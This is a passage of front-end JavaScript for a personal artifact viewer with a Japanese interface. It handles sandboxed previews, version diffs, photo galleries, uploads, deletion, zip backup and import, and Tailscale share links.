  // Don't rebuild the viewer on refresh (would restart a playing video) unless the version changed.
  if (shown === a.id + "/" + ver.version + (src ? "/src" : "")) return;
  shown = a.id + "/" + ver.version + (src ? "/src" : "");
  if (src) {
    // The server's page of the escaped text: no scripts, nothing of the artifact runs
    const u = fileURL(a.id, ver.version, ver.entry) + "?source";
    $("#full").href = u;
    const f = el("iframe", { src: u, title: t("{0}（ソース）", a.title) });
    f.setAttribute("sandbox", "");
    $("#body").replaceChildren(f);
    return;
  }
  // Markdown is viewed through the server's script-free rendering.
  const url = fileURL(a.id, ver.version, ver.entry) + (kind(ver.entry) === "Markdown" ? "?render" : "");
  $("#full").href = url;
  let v;
  switch (kind(ver.entry)) {
    // A link it opens in a new tab is an ordinary page there, not one in this sandbox (blank or broken). Safe: a page
    // of the files origin opened so is still sandboxed by that origin's own CSP, which also decides it for HTML.
    case "HTML": case "Markdown": v = el("iframe", { src: url, title: a.title }); v.setAttribute("sandbox", "allow-scripts allow-forms allow-popups allow-popups-to-escape-sandbox allow-modals allow-downloads"); break;
    // #t=0.1 makes iOS paint the first frame instead of a black box before play.
    case "動画": v = el("video", { src: url + "#t=0.1", controls: true, playsInline: true, preload: "metadata" }); break;
    case "画像": {
      // Several photos uploaded together: show them all, in order, not only the entry
      const imgs = ver.files.filter(f => kind(f) === "画像").sort(byName);
      v = imgs.length < 2 ? el("img", { src: url, alt: a.title, onerror: e => e.target.replaceWith(fileLink(url, ver.entry, "画像")) })
        : gallery(imgs.map(f => fileURL(a.id, ver.version, f)), imgs);
      break;
    }
    // iPhone Safari shows a PDF in a frame as one still page (or nothing): on touch screens, open it in the
    // system's own PDF viewer instead (pages, zoom, search, share).
    case "PDF": v = matchMedia("(pointer: coarse)").matches
      // iOS can't show a PDF in a frame, but Safari draws its first page as an image: a glance at what it is
      ? el("div", { className: "empty pdf" },
          el("a", { href: url, target: "_blank", rel: "noopener" },
            el("img", { src: url, alt: "", onerror: e => e.target.remove() })),
          el("div", { textContent: ver.entry }),
          el("a", { className: "openbtn", href: url, target: "_blank", rel: "noopener", textContent: t("PDF を開く") }))
      : el("iframe", { src: url, title: a.title }); break;
    default: v = fileLink(url, ver.entry);
  }
  $("#body").replaceChildren(v);
}

$("#retry").addEventListener("click", load);
// The description under the title: a tap unfolds it only when it runs past its two lines (at this width)
function descFit() {
  const d = $("#vdesc");
  if (d.hidden || d.getAttribute("aria-expanded") === "true") return;
  const long = d.scrollHeight > d.clientHeight + 1;
  d.tabIndex = long ? 0 : -1;
  if (long) { d.setAttribute("role", "button"); d.setAttribute("aria-expanded", "false"); }
  else { d.removeAttribute("role"); d.removeAttribute("aria-expanded"); }
}
const descToggle = () => { const d = $("#vdesc"); if (d.hasAttribute("role")) d.setAttribute("aria-expanded", String(d.getAttribute("aria-expanded") !== "true")); };
$("#vdesc").addEventListener("click", descToggle);
$("#vdesc").addEventListener("keydown", k => { if (k.key === "Enter" || k.key === " ") { k.preventDefault(); descToggle(); } });
addEventListener("resize", descFit);
// ==== Diff: the version shown against the one before it in its history ====
// The server says which files changed; the text of a changed one is compared here, line by line
const TEXTY = /\.(html?|css|m?js|cjs|jsx|tsx?|mdx?|markdown|txt|json|ya?ml|toml|py|go|rs|swift|sh|srt|vtt|csv|svg|xml)$/i;
// The lines of y against x: [" ", line] kept, ["-", line] gone, ["+", line] new. null: too long to compare here
function lineDiff(x, y) {
  let p = 0, s = 0;
  while (p < x.length && p < y.length && x[p] === y[p]) p++;
  while (s < x.length - p && s < y.length - p && x[x.length - 1 - s] === y[y.length - 1 - s]) s++;
  const a = x.slice(p, x.length - s), b = y.slice(p, y.length - s), n = a.length, m = b.length, w = m + 1;
  if (n * m > 4e6) return null;
  const L = new Uint16Array((n + 1) * w); // L[i*w+j]: the longest common lines of a[i:] and b[j:] (at most 2000)
  for (let i = n - 1; i >= 0; i--) for (let j = m - 1; j >= 0; j--)
    L[i * w + j] = a[i] === b[j] ? L[(i + 1) * w + j + 1] + 1 : Math.max(L[(i + 1) * w + j], L[i * w + j + 1]);
  const ops = x.slice(0, p).map(l => [" ", l]);
  for (let i = 0, j = 0; i < n || j < m;) {
    if (i < n && j < m && a[i] === b[j]) { ops.push([" ", a[i]]); i++; j++; }
    else if (i < n && (j === m || L[(i + 1) * w + j] >= L[i * w + j + 1])) ops.push(["-", a[i++]]); // the old line first
    else ops.push(["+", b[j++]]);
  }
  return ops.concat(x.slice(x.length - s).map(l => [" ", l]));
}
// The changes with three lines around each; the rest as "⋯ N 行". Text only: the artifact's lines never become markup
function diffView(ops) {
  const near = ops.map(() => false);
  ops.forEach((o, k) => { if (o[0] !== " ") for (let d = -3; d <= 3; d++) if (ops[k + d]) near[k + d] = true; });
  const pre = el("pre", { className: "df" });
  let skip = 0;
  const skipped = () => { if (skip) pre.append(el("span", { className: "skip", textContent: "⋯ " + t("{0} 行", skip) + "\n" })); skip = 0; };
  ops.forEach((o, k) => {
    if (!near[k]) { skip++; return; }
    skipped();
    pre.append(el("span", { className: o[0] === "+" ? "add" : o[0] === "-" ? "del" : "", textContent: o[0] + " " + o[1] + "\n" }));
  });
  skipped();
  return pre;
}
const STATUS = { changed: "変更", added: "新規", removed: "なくなった" };
$("#dif").addEventListener("click", async () => {
  const a = cur, ver = a && a.versions.find(x => x.version === (parseHash().v || a.version));
  if (!ver) return;
  $("#df-what").textContent = t("読み込み中…");
  $("#df-list").replaceChildren();
  $("#df").showModal();
  const r = await fetch(`/api/artifacts/${a.id}/diff?v=${ver.version}`).catch(() => null);
  const j = r?.ok ? await r.json().catch(() => null) : null;
  if (cur !== a) return;
  if (!j) { $("#df-what").textContent = r ? t("差分を読み込めませんでした：") + ((await r.text().catch(() => "")).trim() || r.status) : t("送れませんでした。Tailscale の接続を確認してください。"); return; }
  const order = ["changed", "added", "removed", "same"], files = j.files.sort((x, y) => order.indexOf(x.status) - order.indexOf(y.status) || byName(x.name, y.name));
  const same = files.filter(f => f.status === "same").length;
  $("#df-what").textContent = `v${j.from} → v${j.to}` + " · " + (files.length === same ? t("ファイルの中身は同じです") : t("変わったファイル {0}", files.length - same));
  $("#df-list").replaceChildren(...files.filter(f => f.status !== "same").map(f => {
    const li = el("li", {}, el("span", { className: "st " + f.status, textContent: t(STATUS[f.status]) }), el("span", { className: "fn", textContent: f.was ? f.was + " → " + f.name : f.name }));
    if (f.status === "changed" && TEXTY.test(f.name)) {
      const b = el("button", { type: "button", textContent: t("行の差分") });
      b.onclick = async () => {
        b.disabled = true;
        const get = (v, n) => fetch(fileURL(a.id, v, n)).then(r => r.ok ? r.text() : Promise.reject(r.status));
        try {
          const [x, y] = await Promise.all([get(j.from, f.was || f.name), get(j.to, f.name)]);
          const ops = lineDiff(x.split("\n"), y.split("\n"));
          b.replaceWith(ops ? diffView(ops) : el("p", { className: "files", textContent: t("長すぎて、ここでは比べられません") }));
        } catch { b.replaceWith(el("p", { className: "files", textContent: t("読み込めませんでした") })); }
      };
      li.append(b);
    }
    return li;
  }), ...(same ? [el("li", { className: "files", textContent: t("同じファイル {0}", same) })] : []));
});
$("#df-no").addEventListener("click", () => $("#df").close());
$("#src").addEventListener("click", () => { srcFor = srcFor === cur?.id ? "" : cur?.id || ""; show(); });
// Several photos, one under another. Tap one: the viewer opens on it.
function gallery(srcs, names) {
  // one this browser can't draw becomes a link; the photo viewer counts only the photos shown
  const photo = (src, name) => {
    const view = () => viewPhotos([...g.querySelectorAll("img")].indexOf(img));
    const img = pressable(el("img", { src, alt: name, loading: "lazy", onclick: view,
      onerror: () => img.replaceWith(el("a", { href: src, textContent: name, target: "_blank", style: "color:var(--link); padding:8px" })) }), view);
    return img;
  };
  const g = el("div", { className: "gallery" }, ...srcs.map((src, i) => photo(src, names[i])));
  const go = dir => {
    // where each photo starts (8px above it: the list's padding); the next start below the view's top, or the last above it
    const top = g.scrollTop, at = [...g.children].map(p => p.offsetTop - 8);
    const to = dir > 0 ? at.find(y => y > top + 2) : at.findLast(y => y < top - 2);
    g.scrollTo({ top: to ?? (dir > 0 ? g.scrollHeight : 0), behavior: "smooth" });
  };
  const up = el("button", { type: "button", className: "more up", onclick: () => go(-1) }, icon("up"));
  const down = el("button", { type: "button", className: "more down", onclick: () => go(1) }, icon("down"));
  up.setAttribute("aria-label", t("前の写真へ"));
  down.setAttribute("aria-label", t("次の写真へ"));
  const mark = () => {
    up.hidden = g.scrollTop < 4;
    down.hidden = g.scrollTop + g.clientHeight > g.scrollHeight - 4;
  };
  g.addEventListener("scroll", mark, { passive: true });
  // heights are known only as photos load, and the stage can change size
  g.addEventListener("load", mark, true);
  new ResizeObserver(mark).observe(g);
  return el("div", { className: "gwrap" }, g, up, down);
}
// Photo viewer for several photos: swipe (or ← →) between them, starting at photo i
function viewPhotos(i) {
  const pics = [...document.querySelectorAll("#body .gallery img")];
  if (!pics.length) return;
  const s = $("#lb-s");
  s.replaceChildren(...pics.map(p => el("img", { src: p.src, alt: p.alt, loading: "lazy" })));
  $("#lb").showModal();
  s.scrollLeft = i * s.clientWidth;
  lbShow();
}
const lbAt = () => Math.round($("#lb-s").scrollLeft / ($("#lb-s").clientWidth || 1));
function lbShow() {
  const imgs = $("#lb-s").children, i = Math.min(lbAt(), imgs.length - 1);
  $("#lb-n").textContent = `${i + 1} / ${imgs.length}`;
  $("#lb-orig").href = imgs[i].src;
  $("#lb-prev").hidden = i === 0;
  $("#lb-next").hidden = i === imgs.length - 1;
}
const lbGo = d => { const s = $("#lb-s"); s.scrollTo({ left: (lbAt() + d) * s.clientWidth, behavior: "smooth" }); };
$("#lb-prev").append(icon("back"));
$("#lb-next").append(icon("next"));
$("#lb-prev").addEventListener("click", () => lbGo(-1));
$("#lb-next").addEventListener("click", () => lbGo(1));
$("#lb-s").addEventListener("scroll", lbShow, { passive: true });
$("#lb-x").addEventListener("click", () => $("#lb").close());
$("#lb").addEventListener("keydown", e => {
  if (e.key !== "ArrowLeft" && e.key !== "ArrowRight") return;
  e.preventDefault();
  lbGo(e.key === "ArrowRight" ? 1 : -1);
});
$("#lb").addEventListener("close", () => $("#lb-s").replaceChildren());
// With several photos, "open" opens the viewer on the photo in view (you can swipe from there), not a new tab
$("#full").addEventListener("click", e => {
  const g = $("#body .gallery");
  if (!g) return;
  e.preventDefault();
  const top = g.getBoundingClientRect().top;
  const i = [...g.querySelectorAll("img")].findIndex(x => { const r = x.getBoundingClientRect(); return (r.top + r.bottom) / 2 > top; });
  viewPhotos(Math.max(i, 0));
});
// ==== Keys, sidebar, refresh ====
addEventListener("keydown", e => { if (e.key === "Escape" && picked.size && !$("#q").value && !$("dialog[open]:modal")) clearTags(); });
$("#q").addEventListener("input", () => { apply(); findText(); });
// Enter takes the top suggestion (a tag, or with "@" a device).
$("#q").addEventListener("keydown", e => { if (enter(e) && sugs.length) { e.preventDefault(); pickSug(sugs[0]); } });
$("#back").addEventListener("click", () => { location.hash = ""; });

// Sidebar collapse (two-pane only). Remembered per device; storage may be unavailable, which is fine.
function setCollapsed(on) {
  document.body.classList.toggle("collapsed", on);
  $("#side").setAttribute("aria-label", t(on ? "サイドバーを表示" : "サイドバーを隠す"));
  $("#side").setAttribute("aria-expanded", String(!on));
  try { localStorage.setItem("artitail.collapsed", on ? "1" : ""); } catch {}
}
try { setCollapsed(localStorage.getItem("artitail.collapsed") === "1"); } catch { setCollapsed(false); }
$("#side").addEventListener("click", () => setCollapsed(!document.body.classList.contains("collapsed")));
addEventListener("keydown", e => { if ((e.metaKey || e.ctrlKey) && e.key === "\\") { e.preventDefault(); setCollapsed(!document.body.classList.contains("collapsed")); } });
for (const b of ["#reload", "#vreload"]) $(b).addEventListener("click", async () => {
  const id = parseHash().id;
  shown = ""; // the viewer is built again: a file that didn't come (503) comes now
  $(b).classList.add("spin");
  try { await Promise.all([load(), id && fetchOne(id)]); } finally { $(b).classList.remove("spin"); }
});
// Standalone PWAs have no reload button; refresh whenever the app comes back to the foreground.
document.addEventListener("visibilitychange", () => { if (document.visibilityState === "visible") load(); });
// A version published while the viewer stays open shows up: the open artifact is read again now and then (one small GET)
setInterval(() => { const id = parseHash().id; if (id && id !== gone && document.visibilityState === "visible") fetchOne(id); }, 30000);
addEventListener("hashchange", show);
// ↑/↓ or j/k move through the list (not while typing).
addEventListener("keydown", e => {
  if (e.metaKey || e.ctrlKey || e.altKey || $("dialog[open]:modal") || /^(INPUT|SELECT|TEXTAREA|VIDEO)$/.test(document.activeElement?.tagName)) return;
  const d = { ArrowDown: 1, j: 1, ArrowUp: -1, k: -1 }[e.key];
  if (!d || !items.length) return;
  e.preventDefault();
  const i = items.findIndex(x => x.id === parseHash().id);
  const next = items[Math.min(items.length - 1, Math.max(0, i < 0 ? 0 : i + d))];
  location.hash = next.id;
  document.querySelector(`#items a[href="#${next.id}"]`)?.scrollIntoView({ block: "nearest" });
});
// The artifact open, whole. show() runs on every keystroke in the search: one request at a time.
let fetching = "", fetchSeq = 0;
async function fetchOne(id) {
  if (fetching === id) return;
  fetching = id;
  const seen = puts, seq = ++fetchSeq;
  const r = await fetch("/api/artifacts/" + encodeURIComponent(id)).catch(() => null);
  const m = r?.ok ? (await r.json().catch(() => null))?.artifact : null;
  if (fetching === id) fetching = "";
  // A read started later answers for it (A → B → A: the first A's answer may come last, and be older)
  if (seq !== fetchSeq || parseHash().id !== id) return;
  if (r?.status === 404) { gone = id; cur = null; show(); return; } // deleted elsewhere
  // The viewer still says 読み込み中: say why. Retried only with no answer at all: the list would read fine, hide the
  // banner and ask for this again, every 5 s
  if (!m) { if (r) $("#offline").hidden = false; else offline(true); return; }
  if (gone === id) gone = ""; // back (a backup read in): refreshed again
  if (seen !== puts && cur?.id === id) return; // a write's answer came meanwhile: newer than this
  if (!$("#offline").hidden) load(); // back after a failed read: the list says whether all is well again (and hides it)
  cur = m;
  const i = all.findIndex(x => x.id === id), row = brief(m);
  if (i >= 0 && JSON.stringify(all[i]) !== JSON.stringify(row)) { all[i] = row; apply(); } // its row too (a new version)
  else show();
}
// ==== Versions and deleting ====
$("#ver").addEventListener("change", e => {
  const a = cur;
  if (!a) return;
  location.hash = a.id + (+e.target.value === a.version ? "" : "/v" + e.target.value);
});
// With several versions, deleting the one shown is the default; all of them is the other choice.
// What to delete is fixed when the dialog opens.
let rmTarget = null;
$("#del").addEventListener("click", () => {
  const a = cur;
  if (!a) return;
  const v = a.versions.length > 1 ? +$("#ver").value || a.version : 0;
  rmTarget = { id: a.id, v, latest: a.version }; // the server refuses deleting it all if a newer version came meanwhile
  $("#rm-what").textContent = t("「{0}」", a.title);
  $("#rm-mode").hidden = !v;
  $("#rm-one-t").textContent = t("この版（v{0}）だけ", v);
  $("#rm-one").checked = true;
  $("#rm-err").textContent = "";
  $("#rm-go").disabled = false;
  $("#rm").showModal();
});
$("#rm-go").addEventListener("click", async () => {
  const rt = rmTarget;
  if (!rt || $("#rm-go").disabled) return;
  const one = rt.v && $("#rm-one").checked;
  $("#rm-go").disabled = true;
  const r = await fetch(`/api/artifacts/${rt.id}${one ? "/versions/" + rt.v : "?latest=" + rt.latest}`, { method: "DELETE" }).catch(() => null);
  if (r?.status === 409) { // the button stays off: what it would delete has changed
    $("#rm-err").textContent = t("新しい版が出ていたので、削除していません。表示を更新しました。確かめてから、もう一度削除してください。");
    load();
    return;
  }
  if (!r?.ok) {
    $("#rm-err").textContent = t("削除できませんでした：") + (r ? (await r.text()).trim() || r.status : t("接続できません"));
    $("#rm-go").disabled = false;
    return;
  }
  $("#rm").close();
  const m = one && (await r.json()).artifact;
  location.hash = one ? rt.id : ""; // after one version: the latest that is left
  if (m) put(m);
  else { all = all.filter(x => x.id !== rt.id); apply(); }
  load();
});
$("#rm-no").addEventListener("click", () => $("#rm").close());
$("#rm").addEventListener("close", () => { rmTarget = null; });

// ==== Upload: new artifacts and versions (ask() here is the upload dialog, not AI に聞く) ====
// Manual upload: "+" (on iPhone: files, photos) or a drop anywhere (Mac; folders too). The server checks names and paths.
// The target of a new version is fixed when the dialog opens (keys can't change it meanwhile).
let upFiles = [], upTarget = null, xhr = null;
// Enter that isn't the IME confirming a conversion (Safari sends that one after compositionend, as keyCode 229)
const enter = e => e.key === "Enter" && !e.isComposing && e.keyCode !== 229;
// Tags as chips: Enter (or typing , 、) adds what was typed, × or Backspace in the empty field takes one off.
// Known tags are offered as buttons under the field (iOS Safari shows no datalist), narrowed by what is typed.
function tagBox(input) {
  let tags = [], known = [];
  const sug = el("div", { className: "tagsug" });
  input.parentElement.after(sug);
  const hint = () => {
    const q = input.value.trim().toLowerCase();
    sug.replaceChildren(...known.filter(t => !tags.includes(t) && t.toLowerCase().includes(q)).slice(0, 12).map(t =>
      el("button", { type: "button", textContent: "+ #" + t, onclick: () => { input.value = ""; tags.push(t); draw(); input.focus(); } })));
  };
  const draw = () => {
    for (const b of input.parentElement.querySelectorAll("button")) b.remove();
    input.before(...tags.map(tag => {
      const b = el("button", { type: "button", onclick: () => { tags = tags.filter(x => x !== tag); draw(); input.focus(); } }, el("span", { textContent: "#" + tag }), el("b", { textContent: "×" }));
      b.setAttribute("aria-label", t("#{0} を外す", tag));
      return b;
    }));
    hint();
  };
  const commit = () => {
    for (const t of input.value.split(/[,、]/).map(s => s.trim()).filter(Boolean)) if (!tags.includes(t)) tags.push(t);
    input.value = "";
    draw();
  };
  input.addEventListener("keydown", e => {
    if (enter(e)) { e.preventDefault(); commit(); }
    else if (e.key === "Backspace" && !input.value && tags.length) { tags.pop(); draw(); }
  });
  input.addEventListener("input", () => { if (/[,、]/.test(input.value)) commit(); else hint(); });
  input.parentElement.addEventListener("click", e => { if (e.target === input.parentElement) input.focus(); });
  return {
    set(list) { tags = [...list]; input.value = ""; known = [...new Set(all.flatMap(a => a.tags || []))].sort(); draw(); },
    get() { commit(); return tags; }, // what is still typed counts too
  };
}
const upTags = tagBox($("#up-tags")), edTags = tagBox($("#ed-tags"));
// Project: one name, typed or picked from the existing ones (buttons, as for tags). Empty: none.
function projBox(input) {
  const sug = el("div", { className: "tagsug" });
  input.parentElement.after(sug);
  const hint = () => {
    const q = input.value.trim().toLowerCase();
    const names = [...new Set(all.map(a => a.project).filter(Boolean).map(spelled))].sort((x, y) => x.localeCompare(y, "ja"));
    // Narrowed while typing; a name already chosen offers the others
    const exact = names.some(p => p.toLowerCase() === q);
    sug.replaceChildren(...names.filter(p => p.toLowerCase() !== q && (exact || p.toLowerCase().includes(q))).slice(0, 12)
      .map(p => el("button", { type: "button", textContent: p, onclick: () => { input.value = p; hint(); } })));
  };
  input.addEventListener("input", hint);
  return v => { input.value = v; hint(); };
}
const upProj = projBox($("#up-proj")), edProj = projBox($("#ed-proj"));
// The server refuses any path part starting with "." (.git/, .DS_Store): leave those out rather than fail
const visible = x => !x.name.split("/").some(s => s.startsWith("."));
// Same names (photos are often all image.jpg) would fail the upload: number them, case-insensitively like the server
function unique(list) {
  const seen = new Set();
  return list.map(({ file, name }) => {
    let n = name;
    for (let i = 2; seen.has(n.toLowerCase()); i++) n = name.replace(/(\.[^./]*)?$/, m => `-${i}${m}`);
    seen.add(n.toLowerCase());
    return { file, name: n };
  });
}
const fileOf = e => new Promise((ok, ng) => e.file(ok, ng));
async function walk(entry, dir, out) {
  if (entry.isFile) return out.push({ file: await fileOf(entry), name: dir + entry.name });
  const r = entry.createReader();
  // readEntries gives at most 100 at a time (Chrome): read until it gives none
  for (let batch; (batch = await new Promise((ok, ng) => r.readEntries(ok, ng))).length;)
    for (const e of batch) await walk(e, dir + entry.name + "/", out);
}
async function dropped(dt) {
  // Entries must be taken now: the DataTransfer is emptied after the first await
  const entries = [...dt.items].filter(i => i.kind === "file").map(i => i.webkitGetAsEntry?.());
  const plain = [...dt.files].map(f => ({ file: f, name: f.name }));
  if (!entries.length || entries.some(e => !e)) return { list: plain, title: "" };
  const out = [];
  for (const e of entries) await walk(e, "", out);
  // One folder: its contents are the artifact (its index.html at the top, so it is the entry)
  const one = entries.length === 1 && entries[0].isDirectory ? entries[0].name : "";
  return { list: one ? out.map(x => ({ file: x.file, name: x.name.slice(one.length + 1) })) : out, title: one };
}
// forV: the artifact the viewer's 新しい版 was for (the new version is then the choice made)
function ask(list, title, forV) {
  const n = list.length;
  list = unique(list.filter(visible));
  if (!list.length) return void (n && alert(t("追加できるファイルがありません（. で始まる名前は送りません）"))); // else nothing at all would happen
  upFiles = list;
  upTarget = forV || (cur && parseHash().id === cur.id ? { id: cur.id, title: cur.title } : null);
  $("#up-title").value = title || (list.length === 1 ? list[0].name.replace(/\.[^.]*$/, "") : "");
  upTags.set([]);
  upProj(proj === NONE ? "" : proj);
  $("#up-files").textContent = list.length === 1 ? list[0].name : t("{0} 個のファイル：", list.length) + list.slice(0, 3).map(x => x.name).join(t("、")) + (list.length > 3 ? t(" ほか") : "");
  $("#up-mode").hidden = !upTarget;
  if (upTarget) $("#up-old-t").textContent = t("「{0}」の新しい版（ファイルは全部入れ替わる）", upTarget.title);
  $(forV ? "#up-old" : "#up-new").checked = true;
  $("#up-meta").hidden = !!forV;
  $("#up-err").textContent = "";
  $("#up-bar").hidden = true;
  $("#up-go").disabled = false;
  $("#up").showModal();
}
// A new version keeps its title and tags (the server keeps them when these are empty)
for (const r of ["#up-new", "#up-old"]) $(r).addEventListener("change", () => { $("#up-meta").hidden = $("#up-old").checked; });
function send() {
  if (xhr || !upFiles.length) return;
  const fd = new FormData();
  if (upTarget && $("#up-old").checked) fd.append("id", upTarget.id);
  else { fd.append("title", $("#up-title").value.trim()); fd.append("tags", upTags.get().join(",")); fd.append("project", $("#up-proj").value.trim()); }
  for (const { file, name } of upFiles) fd.append("file", file, name);
  // XHR, not fetch: only it reports upload progress (iPhone videos are large)
  const x = xhr = new XMLHttpRequest();
  x.open("POST", "/api/artifacts");
  x.upload.onprogress = e => { if (e.lengthComputable) { $("#up-bar").hidden = false; $("#up-bar").value = e.loaded / e.total; } };
  const failed = why => { xhr = null; $("#up-err").textContent = why; $("#up-go").disabled = false; $("#up-bar").hidden = true; };
  x.onload = () => {
    if (x.status < 200 || x.status >= 300) return failed(t("追加できませんでした：") + (x.responseText.trim() || x.status));
    xhr = null;
    $("#up").close();
    const m = JSON.parse(x.responseText).artifact;
    location.hash = m.id;
    put(m);
    follow(m);
    load();
  };
  x.onerror = () => failed(t("送れませんでした。Tailscale の接続を確認してください。"));
  $("#up-go").disabled = true;
  $("#up-err").textContent = "";
  x.send(fd);
}
$("#up-go").addEventListener("click", send);
$("#up-no").addEventListener("click", () => $("#up").close());
for (const i of ["#up-title", "#up-proj"]) $(i).addEventListener("keydown", e => { if (enter(e)) { e.preventDefault(); send(); } });
// Esc, やめる and closing all end here: an upload under way stops (the server drops what it got)
$("#up").addEventListener("close", () => { xhr?.abort(); xhr = null; upFiles = []; });
// "+": a file, or text copied from Claude or ChatGPT (an HTML page, an SVG, notes), pasted. No file app in between.
// The viewer's 新しい版: the same menu, for the artifact open when it was tapped (on a phone "+" is in the list).
let addFor = null;
const addMenu = a => {
  addFor = a && { id: a.id, title: a.title };
  $("#addm-h").textContent = addFor ? t("「{0}」の新しい版", addFor.title) : t("追加");
  $("#addm").showModal();
};
$("#add").addEventListener("click", () => addMenu(null));
$("#addv").addEventListener("click", () => addMenu(cur));
$("#addm-no").addEventListener("click", () => $("#addm").close());
// ==== Settings: backup and restore ====
// Settings: for now, backup. The zip holds every artifact and version (not the tailnet keys).
let importing = false; // reopening the dialog meanwhile keeps the message and can't start a second one
const impSay = (text, ok) => { $("#set-msg").textContent = text; $("#set-msg").className = ok ? "files" : "err"; };
$("#gear").addEventListener("click", () => { if (!importing && !exportState) impSay(""); $("#set").showModal(); aiStatus().then(refreshShares); }); // links are the owner's
$("#set-no").addEventListener("click", () => $("#set").close());
// 書き出す: the server makes the whole zip, then answers where to save it from, or with a message when something
// can't be read (the link alone would save that as a file). The link then saves that zip: nothing of it is held
// in the page (an iPhone can't keep a backup of videos in memory), and it is made once.
let exportState = ""; // "asking", or "ok": the next click on the link is the one that saves
$("#set-export").addEventListener("click", async e => {
  if (exportState === "ok") { exportState = ""; return; }
  e.preventDefault();
  if (exportState) return;
  exportState = "asking";
  impSay(t("書き出しています…（全部をまとめるので、少しかかります）"), true);
  const r = await fetch("/api/export", { method: "POST" }).catch(() => null);
  const url = r?.ok && (await r.json().catch(() => ({}))).url;
  if (url) {
    impSay(t("まとめ終わりました。保存します"), true);
    exportState = "ok";
    const link = $("#set-export");
    link.href = url;
    link.click();
    link.href = "/api/export";
    return;
  }
  exportState = "";
  impSay(t("書き出せませんでした：") + (r ? (await r.text().catch(() => "")).trim() || r.status : t("接続できません")));
});
$("#imp").addEventListener("change", async () => {
  const f = $("#imp").files[0];
  $("#imp").value = "";
  if (!f || importing) return;
  importing = true;
  $("#imp").disabled = true; // the label opens nothing meanwhile
  impSay(t("読み込んでいます…"), true);
  try {
    const r = await fetch("/api/import", { method: "POST", headers: { "Content-Type": "application/zip" }, body: f }).catch(() => null);
    if (!r?.ok) return impSay(t("読み込めませんでした：") + (r ? (await r.text()).trim() : t("接続できません")));
    const j = await r.json(), failed = Object.entries(j.failed || {});
    impSay([
      t("{0} 件を読み込みました", j.added.length),
      j.skipped.length ? t("{0} 件はもうあるので飛ばしました", j.skipped.length) : "",
      failed.length ? t("{0} 件は読み込めませんでした：", failed.length) + failed.map(([id, why]) => t("{0}（{1}）", id, why)).join(t("、")) : "",
    ].filter(Boolean).join(t("。")), !failed.length);
  } finally {
    importing = false;
    $("#imp").disabled = false;
    load(); // what went in before a failure shows too
  }
});
// ==== Share links, sending and saving ====
// Share links: one version, for people without Tailscale (served through Funnel). Made and revoked only here.
let shareFor = null, shareTimer = 0; // the artifact and version the share dialog is for
const shareRow = (o, withTitle) => {
  const when = o.gone ? t("削除した版") : o.expired ? t("期限切れ") : o.expires ? t("{0} まで", new Date(o.expires).toLocaleDateString(LANG)) : t("無期限");
  const live = o.url && !o.gone && !o.expired;
  const btn = (textContent, onclick) => el("button", { type: "button", textContent, onclick });
  return el("li", {},
    el("div", { textContent: (withTitle ? `${o.title || o.id} ` : "") + `v${o.version} · ${when}` + (o.note ? ` · ${o.note}` : "") }),
    live ? el("div", { className: "u", textContent: o.url })
      : !o.url && !o.gone && !o.expired ? el("div", { className: "u", textContent: t("公開リンクがオンになると URL が出ます") }) : "",
    el("div", { className: "b" },
      live ? btn(t("コピー"), e => navigator.clipboard.writeText(o.url).then(() => e.target.textContent = t("コピーしました"), () => e.target.textContent = t("コピーできませんでした"))) : "",
      live && navigator.share ? btn(t("送る"), () => navigator.share({ url: o.url }).catch(() => {})) : "",
      btn(t("メモ"), async () => {
        const note = prompt(t("メモ（だれに渡すか など。相手には見えません）"), o.note || "");
        if (note === null) return;
        const r = await fetch("/api/shares/" + encodeURIComponent(o.token), { method: "PATCH", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ note }) }).catch(() => null);
        const why = t("メモを保存できませんでした：") + (r ? (await r.text()).trim() : t("接続できません"));
        if (!r?.ok) withTitle ? impSay(why) : $("#sh-err").textContent = why;
        refreshShares();
      }),
      btn(t("取り消す"), async () => {
        if (!confirm(t("このリンクを取り消しますか？ もう開けなくなります。"))) return;
        const r = await fetch("/api/shares/" + encodeURIComponent(o.token), { method: "DELETE" }).catch(() => null);
        // 500: revoked, but not saved (the server's text says what that means), so not "couldn't"
        const why = r?.status === 500 ? (await r.text()).trim() : t("取り消せませんでした：") + (r ? (await r.text()).trim() : t("接続できません"));
        if (!r?.ok) withTitle ? impSay(why) : $("#sh-err").textContent = why;
        refreshShares();
      })));
};
function shareState(st) {
  $("#set-share").checked = st.on;
  const login = st.state === "login" && /^https:\/\//.test(st.auth_url || "");
  $("#set-share-st").replaceChildren(...{
    off: [t("オンにすると、作ったリンクだけがインターネットから見られます。")],
    starting: [t("起動しています…")],
    login: login ? [t("初回だけ、公開リンク用のノードで Tailscale にログインします："), el("a", { href: st.auth_url, target: "_blank", rel: "noopener", textContent: t("ログインする") })] : [t("ログインを待っています…")],
    approve: [t("Tailscale の管理画面で、公開リンク用のノード（名前が -share で終わるもの）を承認してください。")],
    on: [t("公開先：") + st.url],
    error: [t("起動できませんでした：") + st.error + t("（Tailscale の管理画面で Funnel を許可してください。README を参照）")],
    unreadable: [t("設定ファイルを読めませんでした（理由はこの Mac のログにあります）")],
  }[st.state] || [st.state]);
}
let shareSeq = 0; // a slow answer must not overwrite a newer one
async function refreshShares() {
  const inDlg = $("#sh").open, id = inDlg ? shareFor.id : "", seq = ++shareSeq;
  clearTimeout(shareTimer);
  if (!aiSt?.owner) { // the server answers only the owner (aiStatus says who that is)
    $("#set-share-st").textContent = t("この ArtiTail の持ち主だけが使えます。");
    $("#set-shares").replaceChildren();
    return;
  }
  const r = await fetch("/api/shares" + (id ? "?id=" + encodeURIComponent(id) : "")).catch(() => null);
  if (seq !== shareSeq) return;
  const say = inDlg ? s => $("#sh-err").textContent = s : impSay;
  if (!r?.ok) return say(t("公開リンクの状態を読めませんでした：") + (r ? (await r.text()).trim() : t("接続できません")));
  const j = await r.json(), st = j.status;
  if (inDlg && $("#sh").open) {
    $("#sh-list").replaceChildren(...j.shares.map(o => shareRow(o)));
    $("#sh-off").hidden = st.state === "on";
    $("#sh-make").disabled = !st.on; // off: a link would have no URL
    $("#sh-off-t").textContent = t(st.on ? "公開リンクの準備ができていません（設定で状態を確認）。" : "公開リンクがオフです。");
  }
  if ($("#set").open) {
    shareState(st);
    $("#set-shares").replaceChildren(...j.shares.map(o => shareRow(o, true)));
  }
  // Until it serves, links have no URL yet: look again while a dialog shows them
  if (st.on && !["on", "error", "unreadable"].includes(st.state) && ($("#sh").open || $("#set").open)) shareTimer = setTimeout(refreshShares, 2000);
}
$("#set-share").addEventListener("change", async e => {
  const on = e.target.checked;
